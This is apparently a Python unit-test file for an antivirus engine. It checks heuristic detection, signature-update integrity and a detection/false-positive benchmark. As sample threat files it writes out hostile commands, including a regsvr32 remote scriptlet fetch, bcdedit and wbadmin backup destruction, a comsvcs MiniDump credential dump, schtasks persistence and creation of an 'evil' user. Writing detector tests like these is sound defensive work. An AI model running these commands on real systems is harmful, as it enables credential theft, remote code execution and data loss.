"""
BI Antivirus v2.0.0 — Multi-Layer Detection & Benchmark Tests
"""

import hashlib
import json
import shutil
import tempfile
import time
import tracemalloc
import unittest
import zipfile
from pathlib import Path

from bi_antivirus.core.detector import ThreatDetector
from bi_antivirus.database.signatures import EICAR_PLAIN, SignatureDatabase


class TestV200DetectionBenchmark(unittest.TestCase):
    def setUp(self):
        self.tmp_dir = Path(tempfile.mkdtemp(prefix="bi_v200_bench_"))
        self.sig_db = SignatureDatabase(db_path=self.tmp_dir / "sigs.db")
        self.baseline_detector = ThreatDetector(signature_db=self.sig_db, enable_heuristics=False)
        self.v200_detector = ThreatDetector(signature_db=self.sig_db, enable_heuristics=True)

    def tearDown(self):
        shutil.rmtree(self.tmp_dir, ignore_errors=True)

    def test_lolbin_ransomware_and_incremental_signature_integrity(self):
        lol_ps1 = self.tmp_dir / "lolbin.bat"
        lol_ps1.write_text(
            "regsvr32 /s /n /u /i:http://192.0.2.10/stage.sct scrobj.dll\n"
            "bcdedit /set {default} recoveryenabled no\n",
            encoding="utf-8",
        )
        res = self.v200_detector.analyze_file(lol_ps1)
        self.assertTrue(res["is_threat"])
        self.assertIn("Heuristic.LOLBin.Regsvr32Scriptlet", res["heuristic_flags"])
        self.assertIn("Heuristic.Ransomware.BcdeditRecoveryDisable", res["heuristic_flags"])

        inc_payload = json.dumps({
            "version": "2026.12.09.2",
            "hashes": [{
                "sha256": hashlib.sha256(b"BI_V200_TEST_SAMPLE").hexdigest(),
                "threat_name": "BI.Test.IncrementalSample",
                "threat_family": "TestVirus",
                "severity": "HIGH",
                "description": "Incremental test sample",
            }],
        })
        good_sha = hashlib.sha256(inc_payload.encode("utf-8")).hexdigest()
        bad_res = self.sig_db.apply_incremental_signatures(inc_payload, expected_sha256="0" * 64)
        self.assertFalse(bad_res["success"])

        ok_res = self.sig_db.apply_incremental_signatures(inc_payload, expected_sha256=good_sha)
        self.assertTrue(ok_res["success"])
        self.assertEqual(ok_res["imported_count"], 1)

    def test_baseline_vs_v200_detection_and_false_positive_benchmark(self):
        threats_dir = self.tmp_dir / "threats"
        clean_dir = self.tmp_dir / "clean"
        threats_dir.mkdir()
        clean_dir.mkdir()

        # 10 distinct safe attack-pattern samples
        (threats_dir / "ps_dropper.ps1").write_text("powershell -WindowStyle Hidden -Command Invoke-Expression $x", encoding="utf-8")
        (threats_dir / "py_obf.py").write_text("import base64\nexec(base64.b64decode('aGVsbG8='))", encoding="utf-8")
        (threats_dir / "js_eval.js").write_text("eval(atob('YWxlcnQoMSk='))", encoding="utf-8")
        (threats_dir / "vbs_drop.vbs").write_text("Set s = CreateObject(\"ADODB.Stream\")\ns.SaveToFile \"a.exe\"", encoding="utf-8")
        (threats_dir / "persist.bat").write_text("schtasks /create /tn Upd /tr x.exe /sc onlogon\nnet user evil Pass123! /add", encoding="utf-8")
        (threats_dir / "lolbin.bat").write_text("regsvr32 /s /n /u /i:http://192.0.2.5/a.sct scrobj.dll", encoding="utf-8")
        (threats_dir / "cred.bat").write_text("rundll32 comsvcs.dll, MiniDump 640 out.dmp full", encoding="utf-8")
        (threats_dir / "ransom.bat").write_text("bcdedit /set {default} recoveryenabled no\nwbadmin delete catalog -quiet", encoding="utf-8")
        (threats_dir / "invoice.pdf.exe").write_bytes(b"MZ" + b"\x00" * 128)
        (threats_dir / "fake_avatar.png").write_bytes(b"MZ" + b"\x00" * 58 + b"\x40\x00\x00\x00PE\x00\x00" + b"\x00" * 64)

        # 5 clean files (including documentation mentioning CLI commands)
        (clean_dir / "notes.txt").write_text("Normal office notes.", encoding="utf-8")
        (clean_dir / "security_guide.md").write_text("# Notes\n`vssadmin delete shadows /all`\n`bcdedit /set {default} recoveryenabled no`", encoding="utf-8")
        (clean_dir / "config.json").write_text('{"app": "BI Antivirus", "version": "2.0.0"}', encoding="utf-8")
        (clean_dir / "empty.txt").write_bytes(b"")
        (clean_dir / "readme.rst").write_text("BI Antivirus documentation.", encoding="utf-8")

        threat_files = list(threats_dir.iterdir())
        clean_files = list(clean_dir.iterdir())

        base_hits = sum(1 for f in threat_files if self.baseline_detector.analyze_file(f)["is_threat"])
        tracemalloc.start()
        t0 = time.perf_counter()
        v2_hits = sum(1 for f in threat_files if self.v200_detector.analyze_file(f)["is_threat"])
        v2_fp = sum(1 for f in clean_files if self.v200_detector.analyze_file(f)["is_threat"])
        dt = max(time.perf_counter() - t0, 0.001)
        _, peak_bytes = tracemalloc.get_traced_memory()
        tracemalloc.stop()

        print(
            f"WIN_BENCHMARK baseline_hits={base_hits}/{len(threat_files)} "
            f"v200_hits={v2_hits}/{len(threat_files)} v200_fp={v2_fp}/{len(clean_files)} "
            f"speed_fps={round((len(threat_files)+len(clean_files))/dt, 1)} "
            f"peak_ram_mb={round(peak_bytes/(1024*1024), 2)}"
        )
        self.assertEqual(v2_hits, len(threat_files))
        self.assertEqual(v2_fp, 0)
        self.assertGreater(v2_hits, base_hits)


if __name__ == "__main__":
    unittest.main()
